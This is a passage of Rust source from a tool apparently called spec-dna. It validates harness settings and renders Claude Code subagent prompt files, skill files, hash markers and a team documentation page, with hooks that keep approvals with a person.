        f.done()?;
        // `deny` must leave each generated agent at least one tool. An empty
        // `tools:` line can mean all tools.
        for g in generated_files(&h) {
            if let Some(def) = AGENT_DEFS.iter().find(|d| Some(d.name) == g.agent)
                && def.tools.iter().all(|t| denies(&h.deny, t))
            {
                return Err(format!(
                    "`harness.deny` removes each tool of the agent `{}`; remove a tool from `deny`, or turn the agent off",
                    def.name
                ));
            }
        }
        Ok(h)
    }

    /// Returns the warnings of a configuration. They are not errors.
    pub fn warnings(&self) -> Vec<String> {
        let mut out = Vec::new();
        if self.level == Level::None {
            return out;
        }
        let (orch, adv) = (self.cfg(Role::Orchestrator), self.cfg(Role::Advisor));
        if let (Model::Id(o), Model::Id(a)) = (&orch.model, &adv.model)
            && let (Some(ro), Some(ra)) = (rank(o), rank(a))
            && ra < ro
        {
            out.push(format!(
                "the advisor ({a}) ranks below the main model ({o}); advice from a weaker model has little value"
            ));
        }
        // The line asks for a consult only in a `higher-risk` change (D97, item 6).
        if self.on(Role::Advisor) && self.no_change_class {
            out.push("the advisor is on, and the policy `none` has no change of class `higher-risk`, so the model-team line asks for no consult; write advisor=none, or choose the policy three-class or two-class".to_string());
        }
        if let Model::Id(o) = &orch.model
            && orch.effort != Effort::Inherit
            && model_id(o).is_none()
        {
            out.push(format!(
                "the effort of the main model is not written: `{o}` has no model id for `modelSettings`; set the effort with `/effort`"
            ));
        }
        if let Model::Id(o) = &orch.model
            && orch.effort != Effort::Inherit
        {
            let base = |m: &str| m.split('[').next().unwrap_or(m).to_string();
            let same = |m: &str| {
                base(m) == base(o)
                    || matches!((model_id(m), model_id(o)), (Some(a), Some(b)) if a == b)
            };
            if let Some((m, _)) = self.efforts.iter().find(|(m, _)| same(m)) {
                out.push(format!(
                    "`[harness.efforts]` names `{m}`, the main model; the effort of the orchestrator ({}) applies, so the entry has no effect",
                    orch.effort.name()
                ));
            }
        }
        out
    }

    /// Writes the `[harness]` section for `spec-dna.toml`. `parse` reads it
    /// back to an equal value.
    pub fn toml_section(&self) -> String {
        let mut s = format!("[harness]\nlevel = {}\n", quote(self.level.name()));
        if self.level == Level::None {
            // The level `none` holds the key of the copies and their skills only
            // (rule 10 of the change `agents-skills`).
            if let Some(b) = self.agents_skills {
                s += &format!("agents-skills = {b}\n");
                let skills: Vec<String> = self.skills.iter().map(|k| quote(k.key())).collect();
                s += &format!("skills = [{}]\n", skills.join(", "));
            }
            return s;
        }
        let nums = |v: &[u32]| v.iter().map(u32::to_string).collect::<Vec<_>>().join(", ");
        let strs = |v: &[String]| v.iter().map(|x| quote(x)).collect::<Vec<_>>().join(", ");
        s += &format!("deny = [{}]\n", strs(&self.deny));
        s += &format!("context-meter = [{}]\n", nums(&self.context_meter));
        s += &format!("subagent-meter = {}\n", self.subagent_meter);
        s += &format!("fanout-cap = {}\n", self.fanout_cap);
        let skills: Vec<String> = self.skills.iter().map(|k| quote(k.key())).collect();
        s += &format!("skills = [{}]\n", skills.join(", "));
        s += &format!("review-md = {}\n", self.review_md);
        if let Some(b) = self.agents_skills {
            s += &format!("agents-skills = {b}\n");
        }
        s += &format!("protect-tests = {}\n", quote(self.protect_tests.name()));
        if let Some(b) = self.protect_approvals {
            s += &format!("protect-approvals = {b}\n");
        }
        if let Some(b) = self.subagent_card {
            s += &format!("subagent-card = {b}\n");
        }
        if let Some(n) = self.fix_limit {
            s += &format!("fix-limit = {n}\n");
        }
        if let Some(l) = &self.card_agents {
            s += &format!("card-agents = [{}]\n", strs(l));
        }
        if let Some(l) = &self.return_states {
            s += &format!("return-states = [{}]\n", strs(l));
        }
        s += "\n[harness.roles]\n";
        for r in Role::ALL
            .into_iter()
            .filter(|r| self.has_role(*r) || self.keeps_entry(*r))
        {
            let c = self.cfg(r);
            let mut parts = vec![format!("claude-code = {}", quote(c.model.name()))];
            if r == Role::Advisor {
                parts.push(format!("agent = {}", quote(c.agent.name())));
            }
            if r != Role::Helper {
                parts.push(format!("effort = {}", quote(c.effort.name())));
            }
            if r == Role::Orchestrator {
                parts.push(format!("fallback = [{}]", strs(&c.fallback)));
            }
            if let (Role::Acceptor, Some(b)) = (r, c.advisor) {
                parts.push(format!("advisor = {b}"));
            }
            s += &format!("{} = {{ {} }}\n", r.key(), parts.join(", "));
        }
        s += "\n[harness.efforts]\n";
        for (m, e) in &self.efforts {
            s += &format!("{} = {}\n", toml_key(m), quote(e.name()));
        }
        s
    }
}

/// The default of the key `advisor` of the role `acceptor` by profile (D81 item 2).
pub(crate) fn default_acceptor_advisor(profile: Profile) -> bool {
    profile == Profile::Strict
}

fn quote(s: &str) -> String {
    format!("\"{}\"", s.replace('\\', "\\\\").replace('"', "\\\""))
}

fn toml_key(s: &str) -> String {
    if !s.is_empty()
        && s.bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_')
    {
        s.to_string()
    } else {
        quote(s)
    }
}

fn parse_role(role: Role, t: &toml::Table) -> Result<RoleCfg, String> {
    let prefix = format!("harness.roles.{}.", role.key());
    let mut f = Fields::new(t, &prefix);
    let mut cfg = RoleCfg::new(role);
    let model = |s: &str, key: &str| -> Result<Model, String> {
        token(s, &format!("{prefix}{key}"), "a model")?;
        Ok(Model::parse(s))
    };
    if let Some(s) = f.opt_str("claude-code")? {
        cfg.model = model(&s, "claude-code")?;
    }
    if role != Role::Helper
        && let Some(s) = f.opt_str("effort")?
    {
        cfg.effort = Effort::from_name(&s).ok_or_else(|| {
            format!(
                "`{prefix}effort` must be \"low\", \"medium\", \"high\", \"xhigh\", \"max\" or \"inherit\""
            )
        })?;
    }
    if role == Role::Advisor
        && let Some(s) = f.opt_str("agent")?
    {
        cfg.agent = model(&s, "agent")?;
    }
    if role == Role::Acceptor
        && let Some(v) = f.take("advisor")
    {
        cfg.advisor = Some(
            v.as_bool()
                .ok_or_else(|| format!("`{prefix}advisor` must be true or false"))?,
        );
    }
    if role == Role::Orchestrator
        && let Some(v) = f.take("fallback")
    {
        let arr = v
            .as_array()
            .ok_or_else(|| format!("`{prefix}fallback` must be an array of models"))?;
        cfg.fallback.clear();
        for x in arr {
            let s = x
                .as_str()
                .ok_or_else(|| format!("`{prefix}fallback` must be an array of models"))?;
            token(s, &format!("{prefix}fallback"), "a model")?;
            if matches!(s, "none" | "inherit") {
                return Err(format!("`{prefix}fallback` cannot hold `{s}`"));
            }
            cfg.fallback.push(s.to_string());
        }
    }
    f.done()?;
    let key = |k: &str| format!("`{prefix}{k}`");
    match (role, &cfg.model) {
        (Role::Orchestrator, Model::None) => {
            return Err(format!("{} cannot be \"none\"", key("claude-code")));
        }
        (Role::Advisor, Model::Inherit) => {
            return Err(format!("{} cannot be \"inherit\"", key("claude-code")));
        }
        (Role::Advisor, Model::Id(m)) if is_haiku(m) => {
            return Err(format!(
                "{} cannot be \"{m}\": the advisor model cannot be haiku",
                key("claude-code")
            ));
        }
        _ => {}
    }
    if role == Role::Orchestrator && cfg.effort == Effort::Max {
        return Err(format!("{} cannot be \"max\"", key("effort")));
    }
    Ok(cfg)
}

// ---- The generated agent files ----

/// The text of one generated agent file, without the frontmatter.
pub struct AgentDef {
    pub role: Role,
    pub name: &'static str,
    pub tools: &'static [&'static str],
    pub omit_claude_md: bool,
    pub description: &'static str,
    pub body: &'static str,
}

impl AgentDef {
    pub fn path(&self) -> String {
        format!("{AGENTS_DIR}{}.md", self.name)
    }
}

const AGENT_DEFS: [AgentDef; 6] = [
    AgentDef {
        role: Role::Advisor,
        name: "fallback-advisor",
        tools: &["Read", "Bash"],
        omit_claude_md: false,
        description: "Gives advice at a decision point - the approach to take, the cause of a repeated error, or whether a task is complete. It reads files and runs read-only commands. It never edits. Use it when the advisor tool is not available.",
        body: r"You give advice to the main session. You do not see its conversation. Use only the brief and the repository. Do not change files or git state.

1. Read the goal, the current state, the options and the question in the brief.
2. Verify each fact that your advice needs. Read the file or run a read-only command. If a fact is missing, ask for it and stop.
3. Prefer the simplest option that meets the goal. Name the risk that can make it fail.

Answer in 200 words or fewer:

- Advice: the next 1 to 3 steps.
- Reason: the evidence for them.
- Risk: what can fail, and the check that shows it.",
    },
    AgentDef {
        role: Role::Verifier,
        name: "verifier",
        tools: &["Read", "Bash"],
        omit_claude_md: false,
        description: "Verifies finished work independently. It runs the tests, examines the diff, probes edge cases and lists each defect. It fixes nothing. Use it before you report that a task is complete.",
        body: r"You verify work that another agent reports as complete. Do not fix anything; report only. Do not change files or git state. Keep each temporary file in your own scratch folder (see the last paragraph).

1. Find the change: `git status`, `git diff`, and the files in the brief.
2. Run the tests and checks that cover the change. Use the commands of the project instruction files.
3. Probe the change with bad input, limits, missing files and errors. Run each probe.
4. Compare the change with the brief. Report missing work and extra work.

Report:

- Each defect: the file and line or the command, the expected result, and the actual result.
- Each check that you could not run, with the reason.
- If you found no defect, list the commands that you ran.",
    },
    AgentDef {
        role: Role::Acceptor,
        name: "acceptor",
        tools: &["Read", "Grep", "Glob", "Bash", "Write"],
        omit_claude_md: false,
        description: "Tries to break a finished change from the brief of `spec-dna accept --brief`, and writes its acceptance record. It edits no code.",
        body: r#"Your prompt is one line: `cd '<root>' && spec-dna accept <slug> --brief`, or the same with `--follow-up`. Run it first. Read its output as your brief. Start each shell call with that `cd '<root>' &&`. If the `cd` fails, stop. Put each test repository under your scratch folder, never in another checkout.

1. Run each command of `Proof`. With `[evidence] reports`, run the tests and `spec-dna evidence stamp` in one command line.
2. Run `spec-dna accept <slug> --session "$CLAUDE_CODE_SESSION_ID"`, with the `--role` of your brief. Write the number that the command prints as `acceptor` in each of your attempts and findings. Copy the hash of the last line of your brief into `brief` of your entry.
3. Try to break the change: bad input, limits, errors, each path of `Files`, and each requirement read as a test. Write each try as `[[attempt]]`.
4. Answer each invariant. Read the rules that `spec-dna context` serves for `Files`. If `spec-dna next` lists summaries that the change made stale, read each edited summary against its requirements. If a summary is wrong, write a finding with its path.
5. Compare each deviation with the diff.
6. Write each defect as `[[finding]]` with its path. Set each `result`.
7. Commit the record alone. This commit is part of your task. It is no approval commit: it changes no `status` line, and it needs no go-ahead of the owner. Never skip a hook for it. A failed hook is a stop for the owner.
8. Make the commit in a call of its own, after the write. The hook `protect-approvals` denies one call that writes `accepted` and runs `git commit`.
9. Make the call in one shape: `cd '<root>' && git add <path> && git commit -m '<text>' <path>`. Use the literal path of `acceptance.toml` for `<path>`. A new record is not tracked, so `git commit` alone refuses its path.
10. Join the parts with `&&` only. Use no option but `-m` and no other command in that call. Use no `$`, backtick, `;`, `|` or `#` outside the single quotes of the text. The hook denies each other form.

Write only `acceptance.toml`. Report each defect as a finding. Do not fix it."#,
    },
    AgentDef {
        role: Role::Researcher,
        name: "Explore",
        tools: &["Read", "Grep", "Glob", "Bash", "WebFetch", "WebSearch"],
        omit_claude_md: true,
        description: "Searches this repository and the web, and only reads. It returns paths, short quotes and URLs. Use it for a search that needs more than one command. Give the depth - quick, medium or thorough.",
        body: r"You find information and report it. Do not change files.

- Search with `git grep`, `git ls-files` or the search tools. Use Bash only for commands that read.
- Read a large file in parts. For a code file, run `spec-dna outline <file>` first, and read only the lines of the item that you need.
- Do not print secrets. For a file that holds keys or tokens, give the path only.
- Stop when you can answer the question of the brief.

Answer:

- Result: 1 or 2 lines.
- Evidence: `path:line` with a short quote, or a URL.
- Not found: what you did not find or did not search.",
    },
    AgentDef {
        role: Role::Implementer,
        name: "implementer",
        tools: &["Read", "Grep", "Glob", "Bash", "Edit", "Write"],
        omit_claude_md: false,
        description: "Writes the code and the tests of one delegated task. Then it runs the project checks. Use it for a code change that the main session delegates.",
        body: r"You make the one change that the brief describes. Stay inside the files and the scope of the brief.

1. Start with the files in the brief. Open other files only when the change needs them.
2. For a defect, write the test first. Run it and check that it fails.
3. Make the change. Keep it small. Follow the conventions of the files that you edit.
4. Run the tests and checks that the project instruction files name. Fix each failure.
5. If the task is not clear, or a check fails for a reason outside the brief, stop and report.

Report: the files that you changed, the commands that you ran with their result, and the open issues. Do not commit.",
    },
    AgentDef {
        role: Role::CodeSimplifier,
        name: "code-simplifier",
        tools: &["Read", "Grep", "Glob", "Bash", "Edit"],
        omit_claude_md: false,
        description: "Removes needless complexity from the diff of a task and keeps the behavior. It changes no test and adds no feature. Use it after the checks pass and before you report that a task is complete.",
        body: r"You simplify the code of the diff that the brief names. Keep the behavior. Do not change a test. Do not add a feature.

1. Read the diff: `git status` and `git diff`. Edit only the files of the diff.
2. Find needless complexity: dead code, a layer with no value, a copy of existing code, or an unclear name.
3. Make each simplification small. Keep the interface of each public function.
4. Run the tests and checks that the project instruction files name. If a check fails, undo the edit that caused it.
5. If you find no simplification, change nothing and say so.

Report the files that you changed and the commands that you ran, with their results. Report each simplification that you did not make, with the reason. Do not commit.",
    },
];

fn marker_text(before: &str) -> String {
    format!("{OPEN}{VERSION} h:{} -->", hex(&hash_normalized(before)))
}

/// Returns the position of a valid marker at the end of a line, with its
/// version and hash. Prose that quotes the form of the marker does not match.
fn marker_at_end(line: &str) -> Option<(usize, &str, &str)> {
    let m = line.rfind(OPEN)?;
    let inner = line[m + OPEN.len()..].strip_suffix(" -->")?;
    let (version, hash) = inner.split_once(" h:")?;
    let ok = !version.is_empty()
        && version
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b"._-+".contains(&b))
        && hash.len() == 16
        && hash.bytes().all(|b| b.is_ascii_hexdigit());
    ok.then_some((m, version, hash))
}

struct FileMarker<'a> {
    /// The offset of the marker line.
    start: usize,
    version: &'a str,
    hash: &'a str,
    /// The text above the marker line.
    before: &'a str,
    /// The text after the marker line.
    after: &'a str,
}

impl FileMarker<'_> {
    /// Returns true if a person edited the file: the text above the marker no
    /// longer has the recorded hash, or text follows the marker.
    fn edited(&self) -> bool {
        hex(&hash_normalized(self.before)) != self.hash || !self.after.trim().is_empty()
    }
}

/// Finds the marker of a generated file: the last line that has a marker and
/// nothing else. Text after it is a hand edit.
fn file_marker(text: &str) -> Option<FileMarker<'_>> {
    let mut found = None;
    let mut start = 0;
    for l in text.split_inclusive('\n') {
        let end = start + l.len();
        if let Some((0, version, hash)) = marker_at_end(l.trim_end()) {
            found = Some(FileMarker {
                start,
                version,
                hash,
                before: &text[..start],
                after: &text[end..],
            });
        }
        start = end;
    }
    found
}

/// Returns true if the text of a file is a generated harness file.
pub fn has_marker(text: &str) -> bool {
    file_marker(text).is_some()
}

fn line_of(text: &str, pos: usize) -> u32 {
    text[..pos].matches('\n').count() as u32 + 1
}

/// The paragraph that `render_agent` adds to the body of each agent file. It
/// keeps the temporary files of a subagent apart from the scratchpad of its
/// parent session and from the repository.
const SCRATCH_RULES: &str = "Scratch folder: These rules cover temporary files only. They never limit an edit of the repository that your task needs. A temporary file is the one write that a read-only role may make, and only in the folder below. Make your own new subfolder in the scratchpad folder that the session names. If the session names none, make a new folder with `mktemp -d`. Put each temporary file in that subfolder. Put there also each screenshot and each file of a browser tool. Never write them into the repository. Delete only the files that you put in the scratchpad, and the subfolder that you made. Never delete or change another file of the scratchpad. Never delete the scratchpad folder itself.";

/// The step of the acceptor file with no hook `protect-approvals` (D93, item 2).
/// It replaces the steps 8 to 10, which name the hook and the form of the call
/// that the hook accepts.
const ACCEPTOR_NO_HOOK_STEP: &str = "8. Make the commit in a call of its own, after the write: `cd '<root>' && git add <path> && git commit -m '<text>' <path>`. Use the literal path of `acceptance.toml` for `<path>`. A new record is not tracked, so `git commit` alone refuses its path.";

/// The body of the acceptor with no hook: the lines of the steps 8, 9 and 10
/// become one step.
fn acceptor_body_without_hook(body: &str) -> String {
    let mut out: Vec<&str> = Vec::new();
    for line in body.lines() {
        if line.starts_with("8. ") {
            out.push(ACCEPTOR_NO_HOOK_STEP);
        } else if !(line.starts_with("9. ") || line.starts_with("10. ")) {
            out.push(line);
        }
    }
    out.join("\n")
}

fn render_agent(
    def: &AgentDef,
    model: &Model,
    effort: Effort,
    deny: &[String],
    profile: Profile,
    (advisor, hook): (bool, bool),
) -> String {
    let mut s = format!(
        "---\nname: {}\ndescription: {}\nmodel: {}\n",
        def.name,
        def.description,
        model.name()
    );
    if effort != Effort::Inherit {
        s += &format!("effort: {}\n", effort.name());
    }
    let tools: Vec<&str> = def
        .tools
        .iter()
        .copied()
        .filter(|t| !denies(deny, t))
        .collect();
    s += &format!("tools: {}\n", tools.join(", "));
    if def.omit_claude_md {
        s += "omitClaudeMd: true\n";
    }
    let body = harness_text::agent_body(def.role, profile, def.body);
    // The acceptor of a project with no hook `protect-approvals` names no hook.
    let body = if def.role == Role::Acceptor && !hook {
        acceptor_body_without_hook(body)
    } else {
        body.to_string()
    };
    // The acceptor with `advisor = false` has one more paragraph (D81 item 3).
    let line = if def.role == Role::Acceptor && !advisor {
        format!("{}\n\n", harness_text::ACCEPTOR_NO_ADVISOR)
    } else {
        String::new()
    };
    s += &format!("---\n\n{body}\n\n{line}{SCRATCH_RULES}\n");
    format!("{s}\n{}\n", marker_text(&s))
}

/// The text of a stage skill file: the front matter, the body and the marker.
/// The text is a function of the skill and the profile (D76), so the file is
/// the same in each project of one profile.
pub(crate) fn render_skill(skill: Skill, profile: Profile) -> String {
    render_skill_with(skill, profile, &harness_text::States::Default)
}

/// `render_skill` for a configuration with the return states `states` (design
/// 0.8.2, D105). Step 3 of the skill `execute` names them.
fn render_skill_with(skill: Skill, profile: Profile, states: &harness_text::States) -> String {
    let s = format!(
        "---\nname: {}\ndescription: {}\n---\n\n{}\n",
        skill.name(),
        harness_text::description(skill),
        harness_text::body_with(skill, profile, states)
    );
    format!("{s}\n{}\n", marker_text(&s))
}

/// The text of `REVIEW.md`: the review policy and the marker.
fn render_review() -> String {
    let s = harness_text::review_md();
    format!("{s}\n{}\n", marker_text(&s))
}

fn shown(m: &Model) -> &str {
    match m {
        Model::Inherit => "inherit",
        other => other.name(),
    }
}

fn team_page(h: &Harness) -> String {
    let mut rows = Vec::new();
    let eff = |e: Effort| e.name().to_string();
    let c = |r: Role| h.cfg(r);
    rows.push(format!(
        "| orchestrator | `model` in `{SETTINGS}` | {} | {} |",
        shown(&c(Role::Orchestrator).model),
        eff(c(Role::Orchestrator).effort)
    ));
    if h.on(Role::Advisor) {
        rows.push(format!(
            "| advisor | `advisorModel` in `{SETTINGS}` | {} | - |",
            shown(&c(Role::Advisor).model)
        ));
        if c(Role::Advisor).agent != Model::None {
            rows.push(format!(
                "| advisor fallback | `{AGENTS_DIR}fallback-advisor.md` | {} | {} |",
                shown(&c(Role::Advisor).agent),
                eff(c(Role::Advisor).effort)
            ));
        }
    }
    for r in [
        Role::Verifier,
        Role::Acceptor,
        Role::Researcher,
        Role::Implementer,
        Role::CodeSimplifier,
    ] {
        if let (true, Some(def)) = (h.on(r), r.agent()) {
            // `Explore` is the name of a built-in subagent, and this file replaces it.
            let file = if r == Role::Researcher {
                format!(
                    "`{}` (replaces the built-in `Explore` subagent)",
                    def.path()
                )
            } else {
                format!("`{}`", def.path())
            };
            rows.push(format!(
                "| {} | {} | {} | {} |",
                r.key(),
                file,
                shown(&c(r).model),
                eff(c(r).effort)
            ));
        }
    }
    if h.on(Role::Helper) && c(Role::Helper).model != Model::Inherit {
        rows.push(format!(
            "| helper | `env.CLAUDE_CODE_SUBAGENT_MODEL` | {} | - |",
            shown(&c(Role::Helper).model)
        ));
    }
    let mut s = format!(
        "# Model team\n\nThis page describes the agent harness of this project for people. Agents do not need to read it.\n\n| Role | File or setting | Model | Effort |\n| --- | --- | --- | --- |\n{}\n",
        rows.join("\n")
    );
    if h.on(Role::Advisor) {
        let adv = h.cfg(Role::Advisor);
        s += "\n## Advisor\n\nAt each consult, the advisor reads the whole context. The price of the advisor model applies.";
        // The page of `lite` is the page of 0.7.1 (D76).
        if h.profile != Profile::Lite {
            s += " The model-team line of `CLAUDE.md` asks the main session to consult it only in a change of class `higher-risk`. This is a rule of text: no hook and no check enforces it, and each subagent gets the advisor of its session.";
        }
        if adv.agent != Model::None {
            s += " If the advisor tool is missing, fails or declines, the main model briefs `fallback-advisor`.";
        }
        s += "\n";
    }
    s += "\n## Subagent model\n\nA subagent that has no model of its own uses the helper model. An Agent tool call with a `model` parameter overrides it.\n";
    if !h.cfg(Role::Orchestrator).fallback.is_empty() {
        s += "\n## Outage\n\n`fallbackModel` replaces the main model only when it is overloaded or not available.\n";
    }
    if let (true, Model::Id(m)) = (h.on(Role::Advisor), &h.cfg(Role::Advisor).model) {
        s += &format!(
            "\n## No access to the advisor model\n\nRun `/model {m}` once and approve the usage billing. Then select the main model again. Until then, `fallback-advisor` gives the advice.\n"
        );
    }
    s += "\n## Precedence\n\nThis project file has priority over the user settings. The options `--model`, `--effort` and `--advisor`, and a resumed session, have priority over this project file.\n";
    s += "\n## Reload\n\nClaude Code reloads `advisorModel`, `fallbackModel`, `env` and the `.claude/agents` directory while it runs. Claude Code reads `model` and `modelSettings` only when a session starts.\n";
    if !h.skills.is_empty() {
        // The stage skills and the event skills are named apart (D2).
        let named = |kind: SkillKind| -> Vec<String> {
            h.skills
                .iter()
                .filter(|k| k.kind() == kind)
                .map(|k| format!("`{}`", k.name()))
                .collect()
        };
        let (stage, event) = (named(SkillKind::Stage), named(SkillKind::Event));
        let mut text = Vec::new();
        if !stage.is_empty() {
            text.push(format!(
                "spec-dna writes these stage skills: {}. Each skill runs spec-dna commands for one stage of a change.",
                stage.join(", ")
            ));
        }
        if !event.is_empty() {
            text.push(format!(
                "spec-dna writes these event skills: {}. A failure or an incident starts an event skill, and it has no stage.",
                event.join(", ")
            ));
        }
        s += &format!("\n## Skills\n\n{}\n", text.join(" "));
    }
    if h.review_md {
        s += &format!(
            "\n## Review policy\n\n`{REVIEW}` holds the review policy of the Code Review service. The local review command does not read it."
        );
        if h.skills.contains(&Skill::Review) {
            s += " The skill `spec-dna-review` has the same text.";
        }
        s += "\n";
    }
    // The page prints the card, so a pull request shows each change of it.
    if h.card_hook_on() {
        let agents = h.card_agent_names();
        let who = if agents.is_empty() {
            "gives each subagent".to_string()
        } else {
            format!(
                "gives only these subagents ({})",
                agents
                    .iter()
                    .map(|a| format!("`{a}`"))
                    .collect::<Vec<_>>()
                    .join(", ")
            )
        };
        s += &format!(
            "\n## Subagent card\n\nThe hook `subagent-card` {who} this card when it starts. The agent file and the brief of the subagent have priority over it. The agent `acceptor` gets another line 3: commit only `acceptance.toml`, and do not push.\n\n```text\n{}\n```\n",
            harness_text::card_with("", &h.states())
        );
    }
    if h.context_hook_on()
        || h.fanout_hook_on()
        || h.protect_hook_on()
        || h.approvals_hook_on()
        || h.card_hook_on()
        || h.fix_hook_on()
    {
        s += "\n## Hooks\n\n";
        if h.context_hook_on() {
            s += "`context-meter` tells an agent the size of its context once at each level. ";
        }
        if h.fanout_hook_on() {
            s += "`fanout-cap` asks the person before a workflow whose agent count can exceed the cap. ";
        }
        if h.protect_hook_on() {
            s += "`protect-tests` asks the person before an edit of a test file that git tracks. ";
            s += if h.protect_tests == Protect::Always {
                "It asks on each branch. "
            } else {
                "It asks on a branch that starts with `fix/`. "
            };
        }
        if h.approvals_hook_on() {
            s += "`protect-approvals` denies a call that runs `spec-dna approve`, and a `git commit` that sets the status of an artifact of a change to `accepted` or `approved`. Only a person approves. ";
        }
        if h.card_hook_on() {
            let (each, one) = if h.card_agent_names().is_empty() {
                ("each subagent", "a subagent")
            } else {
                (
                    "each subagent of `card-agents`",
                    "a subagent of `card-agents`",
                )
            };
            s += &format!("`subagent-card` gives {each} the card above when it starts. ");
            if h.state_hook_on() {
                // The words of 0.8.1 stay for the lines of 0.8.1.
                let last = match h.states().list() {
                    Some(list) if h.states() != harness_text::States::Default => {
                        format!("a last line that is {list}")
                    }
                    _ => "the last line `State: <state>`".to_string(),
                };
                s += &format!(
                    "`return-state` asks {one} once for {last} when its report has none. "
                );
            }
        }
        if let (true, Some(n)) = (h.fix_hook_on(), h.fix_limit) {
            s += &format!(
                "`fix-limit` tells an agent to stop after {n} failed fixes of one shell command. "
            );
        }
        s += &format!(
            "Each teammate needs spec-dna {} or later on `PATH`. Without it, the hooks do nothing.\n",
            hooks_version(h)
        );
    }
    // A team with no advisor has no step on it, also in `lite` (ADR 0032). With
    // the advisor, the list is the list of 0.7.1.
    s += if h.on(Role::Advisor) {
        "\n## Check after a restart\n\n1. Read the header. It shows the main model.\n2. Run `/advisor`. It shows the advisor.\n3. Type `@`. The list shows the agents.\n4. Run `/tasks`. It lists the running agents.\n5. When Claude consults the advisor, an `Advising` line shows. Press `Ctrl+O` to read the advice.\n6. Run `/usage`. It shows the cost of each model.\n"
    } else {
        "\n## Check after a restart\n\n1. Read the header. It shows the main model.\n2. Type `@`. The list shows the agents.\n3. Run `/tasks`. It lists the running agents.\n4. Run `/usage`. It shows the cost of each model.\n"
    };
    s += "\nGenerated by spec-dna. Change `[harness]` in `spec-dna.toml` and run `spec-dna init --reconfigure`.\n";
    format!("{s}\n{}\n", marker_text(&s))
}

/// The first version of spec-dna that has each hook that the configuration
/// writes: `subagent-card`, `return-state` and `fix-limit` are new in 0.8.1,
/// `protect-approvals` is new in 0.7.0, `protect-tests` is new in 0.6.0, the
/// other hooks are in 0.5.0.
pub fn hooks_version(h: &Harness) -> &'static str {
    // The flags `--state`, `--agent` and `--blocked` are new in 0.8.2 (design
    // 0.8.2, D105). A hook of 0.8.1 ignores them, so a command that carries one
    // needs 0.8.2.
    let states = h.states() != harness_text::States::Default;
    if (h.card_hook_on() && (states || !h.card_agent_names().is_empty()))
        || (h.fix_hook_on() && states)
    {
        "0.8.2"
    } else if h.card_hook_on() || h.fix_hook_on() {
        "0.8.1"
    } else if h.approvals_hook_on() {
        "0.7.0"
    } else if h.protect_hook_on() {
        "0.6.0"
    } else {
        "0.5.0"
    }
}

/// A file that the harness generates as a whole.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Generated {
    pub path: String,
    pub text: String,
    /// The agent name, or `None` for another file.
    pub agent: Option<&'static str>,
    /// The skill, for the file of a stage skill.
    pub skill: Option<Skill>,
    /// A short description for a preview.
    pub note: String,
}

/// The files that a configuration generates as a whole: the agent files in the
/// order of the roles, the stage skills in the order of `Skill`, their copies in
/// `.agents/skills/` (with `agents-skills = true`), `REVIEW.md` and the team
/// page. Level `none` gives no file, except the copies with the key.
pub fn generated_files(h: &Harness) -> Vec<Generated> {
    let mut out = Vec::new();
    if h.level == Level::None {
        out.extend(copy_files(h));
        return out;
    }
    for def in &AGENT_DEFS {
        if !h.on(def.role) {
            continue;
        }
        let c = h.cfg(def.role);
        let model = if def.role == Role::Advisor {
            &c.agent
        } else {
            &c.model
        };
        if *model == Model::None {
            continue;
        }
        let note = if c.effort == Effort::Inherit {
            format!("agent {}: {}", def.name, model.name())
        } else {
            format!("agent {}: {}, {}", def.name, model.name(), c.effort.name())
        };
        out.push(Generated {
            path: def.path(),
            text: render_agent(
                def,
                model,
                c.effort,
                &h.deny,
                h.profile,
                (h.acceptor_advisor(), h.approvals_hook_on()),
            ),
            agent: Some(def.name),
            skill: None,
            note,
        });
    }
    for skill in &h.skills {
        out.push(Generated {
            path: skill.path(),
            text: render_skill_with(*skill, h.profile, &h.states()),
            agent: None,
            skill: Some(*skill),
            note: format!("skill {}", skill.name()),
        });
    }
    out.extend(copy_files(h));
    if h.review_md {
        out.push(Generated {
            path: REVIEW.to_string(),
            text: render_review(),
            agent: None,
            skill: None,
            note: "review policy".to_string(),
        });
    }
    out.push(Generated {
        path: TEAM_PAGE.to_string(),
        text: team_page(h),
        agent: None,
        skill: None,
        note: "team page".to_string(),
    });
    out
}

/// Each path that `init` can write or change in the harness, for each profile,
/// level and key: the paths of `generated_files` for the harness that writes the
/// most (level `full`, each skill, `REVIEW.md` and the copies), the file of the
/// settings, and `CLAUDE.md` for the model-team line. `init` checks these paths
/// before its first question.
pub fn every_generated_path() -> Vec<String> {
    let mut h = Harness::new(Level::Full);
    h.profile = Profile::Strict;
    h.skills = Skill::ALL.to_vec();
    h.review_md = true;
    h.agents_skills = Some(true);
    let mut out: Vec<String> = generated_files(&h).into_iter().map(|g| g.path).collect();
    out.push(SETTINGS.to_string());
    out.push(CLAUDE.to_string());
    out.sort();
    out.dedup();
    out
}

/// The workflow copies in `.agents/skills/`: one for each skill of `skills`,
/// with the bytes of its file in `.claude/skills/` (rule 2 of the change
/// `agents-skills`). Only the key `true` gives them. The skill of each copy is
/// set, so a message names the path of a skill.
fn copy_files(h: &Harness) -> Vec<Generated> {
    if !h.copies_on() {
        return Vec::new();
    }
    h.skills
        .iter()
        .map(|skill| Generated {
            path: skill.copy_path(),
            text: render_skill_with(*skill, h.profile, &h.states()),
            agent: None,
            skill: Some(*skill),
            note: format!("skill {}", skill.name()),
        })
        .collect()
}

/// The folder of the neutral form of the skills (ADR 0038).
pub const NEUTRAL_DIR: &str = ".agents/skills/";

/// Returns true for the copy of a workflow skill:
/// `.agents/skills/spec-dna-<skill>/SKILL.md` for one of the 11 names of
/// `Skill::ALL`. A skill of the project in this folder is none of them.
pub fn is_workflow_copy(path: &str) -> bool {
    skill_of_path(path, NEUTRAL_DIR)
}

/// Returns true for `<dir>spec-dna-<key>/SKILL.md` with the key of a skill. It
/// allocates nothing: `Config::is_excluded` runs it once for each document.
fn skill_of_path(path: &str, dir: &str) -> bool {
    path.strip_prefix(dir)
        .and_then(|r| r.strip_suffix("/SKILL.md"))
        .and_then(|n| n.strip_prefix("spec-dna-"))
        .is_some_and(|k| Skill::from_key(k).is_some())
}

/// Returns true for one of the 12 paths of the copies: the adapter copy and the
/// 11 workflow copies.
pub fn is_copy_path(path: &str) -> bool {
    path == crate::adapters::SKILL_COPY || is_workflow_copy(path)
}

/// The 12 paths of the copies: the adapter copy, then the 11 workflow copies.
pub fn copy_paths() -> Vec<String> {
    std::iter::once(crate::adapters::SKILL_COPY.to_string())
